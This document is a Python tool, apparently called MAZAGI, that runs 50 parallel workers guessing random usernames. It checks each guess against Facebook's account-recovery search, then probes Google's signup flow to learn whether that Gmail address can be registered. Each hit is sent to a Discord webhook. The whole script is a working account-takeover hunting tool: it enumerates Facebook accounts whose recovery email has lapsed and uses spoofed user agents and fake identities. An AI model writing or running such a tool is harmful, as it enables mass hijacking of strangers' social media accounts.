import asyncio
import aiohttp
import random
import os
import uuid
import json
import aiofiles

from user_agent import generate_user_agent as ua
from faker import Faker
from rich import print as p

# ✦ تثبيت مكتبة cfonts تلقائياً إذا مو موجودة
try:
    from cfonts import render
except ImportError:
    os.system('pip install python-cfonts')
    from cfonts import render

# ✦ الحقوق
DEV_NAME = "By 2019"

# ✦ رابط مؤقت لحين تجهيز رابط ثابت
GIF_URL = (
    "https://cdn.discordapp.com/attachments/1580512610585944104/"
    "1582384086385950791/BF9763C4-2A73-4A32-A0D5-08D7C4913086.gif"
    "?ex=6b228d85&is=6b213c05&hm=971f3ad7a57179047eec2f2c69a2459ff58295882a23413491fbb84034be4568&"
)

GF, BF, GE, BE = 0, 0, 0, 0
Fk = Faker()

# ✦ ألوان بسيطة
R = '\033[1;31m'
G = '\033[1;32m'
Y = '\033[1;33m'
B = '\033[1;34m'
C = '\033[1;36m'
W = '\033[1;39m'
X = '\033[0m'


def splash():
    os.system('cls' if os.name == 'nt' else 'clear')
    output = render('MAZAGI', colors=['red', 'yellow'], align='center')
    print(output)
    print(f"\n{C}   {DEV_NAME}{X}\n")


def dashboard():
    os.system('cls' if os.name == 'nt' else 'clear')
    output = render('MAZAGI', colors=['red', 'yellow'], align='center')
    print(output)
    print(f"\n{G}[ God FB ]{X} {GF}   {R}[ Bad FB ]{X} {BF}")
    print(f"{G}[ God EM ]{X} {GE}   {R}[ Bad EM ]{X} {BE}")
    print(f"\n{C}{DEV_NAME}{X}\n")


def login():
    webhook_url = input(f'{W}[{C}+{W}]{Y}Enter Your Webhook:{R} ').strip().strip('"').strip("'")
    os.system('cls' if os.name == 'nt' else 'clear')
    return webhook_url


async def post_webhook(session, webhook_url, content, gif_url=None):
    payload = {"content": content}
    if gif_url:
        payload["embeds"] = [{"image": {"url": gif_url}}]

    try:
        async with session.post(webhook_url, json=payload, timeout=20) as r:
            await r.read()
    except Exception:
        pass


async def send(user, accounts, session):
    acc = accounts[0]
    name  = acc.get('name', 'N/A')
    links = acc.get('linked_profiles_count', 0)
    photo = acc.get('photo_url', '')

    info_account = f'''
✅ 𝗔𝗖𝗢𝗨𝗡𝗧 𝗙𝗢𝗨𝗡𝗗
━━━━━━━━━━━━━━━━•
👤 𝗡𝗮𝗺𝗲 : {name}
📧 𝗘𝗺𝗮𝗶𝗹 : {user}@gmail.com
🔗 𝗟𝗶𝗻𝗸𝗲𝗱 : {links}
━━━━━━━━━━━━━━━━•
{DEV_NAME}
'''

    try:
        async with aiofiles.open('MAZAGI_results.txt', 'a', encoding='utf-8') as ff:
            await ff.write(info_account + "\n")
    except Exception:
        pass

    payload = {"content": info_account}
    embeds = []
    if GIF_URL:
        embeds.append({"image": {"url": GIF_URL}})
    if photo:
        embeds.append({"image": {"url": photo}})
    if embeds:
        payload["embeds"] = embeds

    try:
        async with session.post(Webhook_URL, json=payload, timeout=20) as r:
            await r.read()
    except Exception:
        pass


async def gmail(user, accounts, session):
    global GF, BF, GE, BE
    name  = str(Fk.name())
    year  = str(random.randrange(1980, 2010))
    month = str(random.randrange(1, 12))
    day   = str(random.randrange(1, 28))
    headers = {
        'authority': 'accounts.google.com',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;b3;q=0.7',
        'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
        'user-agent': str(ua()),
        'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
        'x-client-data': 'CMbxygE=',
    }
    params = {
        'biz': 'false',
        'continue': 'http://support.google.com/mail/answer/56256?hl=ar',
        'ec': 'GAlAdQ',
        'flowEntry': 'SignUp',
        'flowName': 'GlifWebSignIn',
        'hl': 'ar',
        'authuser': '0',
    }

    try:
        async with session.get('https://accounts.google.com/lifecycle/flows/signup', params=params, headers=headers) as res:
            res_url = str(res.url)
            res_text = await res.text()

        TL = res_url.split('TL=')[1].split()[0]
        at = res_text.split('"SNlM0e":"')[1].split('"')[0].replace(':', '%3A')
        xr = res_text.split('"Qzxixc":"')[1].split('"')[0]

        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'user-agent': str(ua()),
            'x-chrome-connected': 'source=Chrome,eligible_for_consistency=true',
            'x-client-data': 'CMbxygE=',
            'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
            'x-goog-ext-391502476-jspb': f'["{xr}"]',
            'x-same-domain': '1',
        }

        params = {
            'rpcids': 'E815hb',
            'source-path': '/lifecycle/steps/signup/name',
            'f.sid': '8878106518468624430',
            'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
            'hl': 'ar',
            'TL': TL,
            '_reqid': '129653',
            'rt': 'c',
        }

        data = f'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{name}%D8%AC%D9%86%D8%B1%D8%A7%D9%84%5C%22%2C%5C%22%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2Cnull%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'

        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data) as rex:
            await rex.read()

        params = {
            'rpcids': 'eOY7Bb',
            'source-path': '/lifecycle/steps/signup/birthdaygender',
            'f.sid': '8878106518468624430',
            'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
            'hl': 'ar',
            'TL': TL,
            '_reqid': '429653',
            'rt': 'c',
        }
        data = f'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{year}%2C{month}%2C{day}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22%3Ce7dqt-8CAAYS9oQNMvaNI-E0kDL2R8b0ADQBEArZ1Ii0ewZerS_7PBbUbK96k4d-7EUxCP2CNXM6XGobK0PC7E4HshzM1i7q2FVJ94jazQAAAwedAAAAKqcBB7EATTRIdjiLSgfcYKbEmqvAUgvTdx47_HplH3SQ0tr7csO3cf_aXFTEVFv9kA1RjEYYe9qfVreYjX4nVaFxRkvoFij3x6CiWd_z9-QD6m1bVgaqUu8nJlmtfsAihcv-HolbkeE8dfLkxoQtSyA_uhBUsZFX6A56Ul-A2T4c__nyopEGMXYZbvo2yorCm1rfQhJqwnHJCLT5xAACQg0fFT_yvhQj_3WSPfDc7QANHJgxzcH6kdHY0n-U_U1gbi0eJ0B0hrq_BTWwcPrGQAhBIgJBkMsXgu3eo3Mdx0zXF_0rNfkpF_8HSycSWLNTR38PS__rB1LvS5P2YRtCRavP9byAZ-CN_roEhEc9Qx3OI_VWdUlCASoMYp3lX1TapTw-KcHNA481z5tGLY__Z5CdTUyHtqeEJcOI1pU0axO0q2ATMZXO0P9YdP9NlO5Qhdubh90ZaT1O3zmDPoGiHYZ8ol0qRsxKwDwsqh8OpxaIShfjura9MnJj0Rn3ZcW2Pbvmg2vjpGobqe7X5hwrjytE5WsYtZgoUSQFUgIgqCdKs70n_mDvItjF2fEGu0g9q7a6ozXJR2-ZTUxpbMIktze_ttp_rICWGXBo1N3VIz0fgRHKEfd1E--QQ4MV9n6Fl_EkhphO5fUJFGYitCK1OEBjZL3sG6TxUxwLzq5bZwT0_x3_w2iZZFWad4oaI9UiIgHs09PSj7O0oV1IZcaL2MxPlrSP4_oXpgb8WS_TeovMGaYNtERgJEkjywqOIQU86X-O5rySXn3_ZyFBBaBDRhhWtJ93_4TIUe7Xb6zrNOpH9lhFWPV8j9sD_f_78HwE1MMCVPZ4_Yb-YxPODcvpAyl7_LgxY0IbIuqntFiGdLH277Hgj2LdEf-GwSNXDONR8bgD_f8Hd2ynPWu6aiiXGqDAF6zqUSk_8gGYcPaVKvj-xR-Ay8eBeZg32brhuFiDbDbd-7aWuJ_qvP9F5CvIPbaMh1IMUuCq18Ek7zjxh4nRLs8oN_Bf4biSl5_-9A9svKzrS_BMqfC2GYmBkWyCaf50TJ8ImgAFdA3xSerzi5UTahcK6F3B7E2wuH8sUi-yEDi_VHX9zAatz8A8WFSuK_D1Fp6kHEMOXtDjI4iDZHIn-ytQGNeoJoKhTfoPlQ4vhDtzH1BP3RuqzuHyGxCvbwvclsl4rV4gEqcR7hxuzt6WRmn6KGP4UXncpZKi0SliLpPCQMLLtdUvZqUhaN9FYMkdp2AkVJC4qhmbYsQYQBGAzklyvjUCh4DoQs9mhl9HlSMjcpCV-OJkCKMcButOvDrD0nQuANzusT419Ox1oVgEsUMdErZfywBm7YDqGth1T97anpiAeFG_QeDabJzidbHSD6WRgqwFs4dJ9mv7M5HPg2xX5j10244kIbc5UQgL68TVClLj83QNdpSZZMu5kNREbjOs3NELDv4f2wVzI5cFQyld0PkGfsI4CgobzFXgkqcyKbvmi4TkmCH6jkzJK8bx986hQGjVdX31Gg9bexhNXD2wlohQQfQUwpxIKu2TLFT_TZyPMGAIlFw89NHAH-NXSa1oXuOY_zgH7T2ESNQ4P3DjkUGPOBxl6AyqEh2DkKbwvOhRP3Yo7ceAVMpwxKYjwmaHD6OmZhnNF603lgvuKPfjdIwgYL66EnYel7S5tY3MOHlTFeM29gMzh8nC86bTKZwxRf2KlT5b-8mGAbrEcggQXdZp7PBi5M5xw9KxboB_Jf_mpgoRBl-_tgsWiQil4VVWICp-QVB94lLM1UWwGBR34kb5IbDDbl7LE-9s1qGcNVGL6q6YLRiJjL1M-roVJSn-JZQEuzoG7pBceotln2l87YTtN2jTB0w_xBtzH_O8H18cwF0QMNWwO_F-AsM21hmKPNCFoctsTWdmiPR4D2py1MjaNZoQe499SxOUGsFyiUI-ij2B2HNB_5LWUUxA4i9M9hQXE2bN8jqYc-AWq9hauHIXfkin5JpUoEPuLa4xyL2dwUZYK1xrg8gWOGhW0o9dLvWewAhM12XFUyXVHvIjUdJgqX26T3wmIJW6AiEAhvWHyuhoDQQuUG30mJeeG4YLm2_LORmSa6QGmmPjXAkFt-mMcvVAep3AjteJTozNvKAXIp5kd35fyJtLgkMRP-J1IqhyneiuajBTvldAXxBZsh5SzmMamwzjnrOzZ-yD94odwwiBduS16F2yiz3N5-pOqklt3AiRTD13-CRniPl6MASfSujoX3XADBAJujd6eURxhbx-ef_RhxdbpucwtDc2tmaL9LFjHh-RUDROvHOS1dKKCH31TtrnwjOjYG-shDoYsF0zRl7cUVzMNdVOxQ_jB7ttmFeEWX2mgkDJ6M78DdwcyRvtYH2tb8uNOXXa5WQwvgmk7L7-Aa1Zn10%5C%22%2C%5Bnull%2Cnull%2C%5C%22http%3A%2F%2Fsupport.google.com%2Fmail%2Fanswer%2F56256%3Fhl%3Dar%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5C%22GAlAdQ%5C%22%5D%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'

        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data) as response:
            await response.read()

        params = {
            'rpcids': 'NHJMOd',
            'source-path': '/lifecycle/steps/signup/username',
            'f.sid': '8878106518468624430',
            'bl': 'boq_identity-account-creation-evolution-ui_20250319.07_p0',
            'hl': 'ar',
            'TL': TL,
            '_reqid': '1029653',
            'rt': 'c',
        }

        data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{user}%5C%22%2C1%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C0%2C196219%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={at}&'

        async with session.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data) as response:
            reg = await response.text()

        if 'password' in reg:
            GE += 1
            await send(user, accounts, session)
        else:
            BE += 1

        dashboard()
        p(f'[green bold]God FB[yellow bold] : [green bold]{GF}  '
          f'[red bold]Bad EM[yellow bold] : [red bold]{BE}  '
          f'[green bold]God EM[yellow bold] : [green bold]{GE}  '
          f'[red bold]Bad FB[yellow bold] : [red bold]{BF}')
    except Exception:
        pass


async def facebook(session):
    global GF, BF, GE, BE
    while True:
        try:
            user = ''.join(random.choice('qwertyuiopasdfghjklzxcvbnm') for _ in range(random.randint(6, 8)))
            headers = {
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.facebook.com',
                'referer': 'https://www.facebook.com/login/identify/?_rdr',
                'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
                'x-fb-friendly-name': 'CAAFBAccountSearchViewQuery',
                'x-fb-lsd': 'AdRT1Cx4EOvtz257YlRaehai_kY',
            }

            params = {
                "params": {
                    "cipher_text": None,
                    "context": "recover",
                    "event_request_id": str(uuid.uuid4()),
                    "friend_name": "",
                    "search_query": user + "@gmail.com",
                    "waterfall_id": str(uuid.uuid4())
                }
            }

            data = {
                'av': '0',
                '__user': '0',
                '__a': '1',
                '__req': 'b',
                'lsd': 'AdRT1Cx4EOvtz257YlRaehai_kY',
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'CAAFBAccountSearchViewQuery',
                'variables': json.dumps(params),
                'doc_id': '27012969198380071',
                'server_timestamps': 'true',
            }

            async with session.post('https://www.facebook.com/api/graphql/', headers=headers, data=data) as re:
                res = await re.text()

                # ✦ حماية من الردود الفارغة أو غير JSON
                try:
                    parsed = json.loads(res)
                except (json.JSONDecodeError, ValueError):
                    BF += 1
                    dashboard()
                    p(f'[green bold]God FB[yellow bold] : [green bold]{GF}  '
                      f'[red bold]Bad EM[yellow bold] : [red bold]{BE}  '
                      f'[green bold]God EM[yellow bold] : [green bold]{GE}  '
                      f'[red bold]Bad FB[yellow bold] : [red bold]{BF}')
                    continue

                accounts = parsed.get('data', {}).get('caa_ar_fb_account_search', {}).get('accounts', [])
                if accounts:
                    GF += 1
                    await gmail(user, accounts, session)
                else:
                    BF += 1
                dashboard()
                p(f'[green bold]God FB[yellow bold] : [green bold]{GF}  '
                  f'[red bold]Bad EM[yellow bold] : [red bold]{BE}  '
                  f'[green bold]God EM[yellow bold] : [green bold]{GE}  '
                  f'[red bold]Bad FB[yellow bold] : [red bold]{BF}')
        except Exception:
            continue


async def main():
    test_msg = (
        "**اشتغلت الاداه**\n"
        "**اي صيد ينصاد ينرسلك علطول على الويب هوك**\n\n"
        f"{DEV_NAME}"
    )
    connector = aiohttp.TCPConnector(limit=50, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        await post_webhook(session, Webhook_URL, test_msg, GIF_URL)
        tasks = [asyncio.create_task(facebook(session)) for _ in range(50)]
        await asyncio.gather(*tasks)


if __name__ == '__main__':
    splash()
    Webhook_URL = login()
    dashboard()

    if os.name == 'nt':
        try:
            asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
        except AttributeError:
            pass
    asyncio.run(main())
